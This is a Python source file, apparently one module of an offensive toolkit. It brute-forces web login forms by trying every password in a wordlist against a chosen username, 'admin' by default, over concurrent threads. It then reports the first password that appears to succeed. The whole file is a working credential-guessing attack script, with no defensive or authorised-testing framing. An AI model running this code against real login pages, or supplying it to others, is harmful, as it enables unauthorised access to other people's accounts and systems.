#!/usr/bin/env python3
# modules/auth/brute.py - Login form brute forcer

import concurrent.futures
from pathlib import Path
from utils.color import green, red, yellow, cyan
from utils.http import post, get

WORDLIST = Path(__file__).resolve().parents[2] / "wordlists" / "passwords.txt"

def run(url, user_field="username", pass_field="password", user="admin", method="POST", success_indicator=None, threads=10, wordlist=None):
    print(cyan(f"\n[+] Login brute → {url}"))
    print(yellow(f"[*] User: {user} | fields: {user_field}/{pass_field}"))

    wl = Path(wordlist) if wordlist else WORDLIST
    passwords = [l.strip() for l in wl.read_text().splitlines() if l.strip()]

    found = []

    def try_pass(pwd):
        data = {user_field: user, pass_field: pwd}
        if method.upper() == "POST":
            r = post(url, data=data, timeout=8)
        else:
            r = get(url, timeout=8)  # simplistic
        if r is None:
            return None
        body = r.text.lower()
        # heuristic success
        if success_indicator and success_indicator.lower() in body:
            return pwd
        if r.status_code in (302, 301) and "location" in r.headers:
            loc = r.headers["location"].lower()
            if "login" not in loc and "error" not in loc:
                return pwd
        if "invalid" not in body and "incorrect" not in body and "failed" not in body and "wrong" not in body:
            if r.status_code == 200 and len(body) > 500:  # rough
                return pwd
        return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as exe:
        futures = {exe.submit(try_pass, p): p for p in passwords}
        for fut in concurrent.futures.as_completed(futures):
            res = fut.result()
            if res:
                print(green(f"[+] FOUND → {user}:{res}"))
                found.append(res)
                break  # stop on first

    if not found:
        print(red("[-] No password found in wordlist"))
    return found

if __name__ == "__main__":
    import sys
    if len(sys.argv) < 2:
        print("Usage: python brute.py <login_url> [username]")
        sys.exit(1)
    user = sys.argv[2] if len(sys.argv) > 2 else "admin"
    run(sys.argv[1], user=user)
